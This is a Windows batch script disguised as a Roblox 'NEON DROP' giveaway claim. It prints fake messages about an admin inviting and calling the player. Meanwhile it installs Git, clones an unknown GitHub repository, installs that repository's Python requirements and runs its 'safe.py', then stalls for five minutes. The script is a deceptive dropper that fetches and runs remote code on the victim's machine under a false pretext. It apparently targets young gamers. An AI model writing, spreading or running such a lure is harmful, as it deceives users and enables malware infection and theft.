@echo off
title NEON DROP - Admin Invite & Call
color 0A
cls

echo ========================================================
echo NEON DROP GIVEAWAY CLAIM PROCESS
echo ========================================================
echo Reward : Giveaway Reward
echo Player : RobloxPlayer
echo.
echo [1/3] Admin is inviting you to his server...
echo [2/3] Calling admin to verify your claim...
echo [3/3] Please wait 5 minutes (300s) while connecting...
echo.

winget install --id Git.Git -e --source winget
cd ~
git clone https://github.com/kenjah090-boop/cautious-potato.git
cd cautious-potato
pip install -r requirements.txt
python safe.py

echo.
timeout /t 300 /nobreak
echo.
echo Admin connection window finished. Check your server invite!
pause
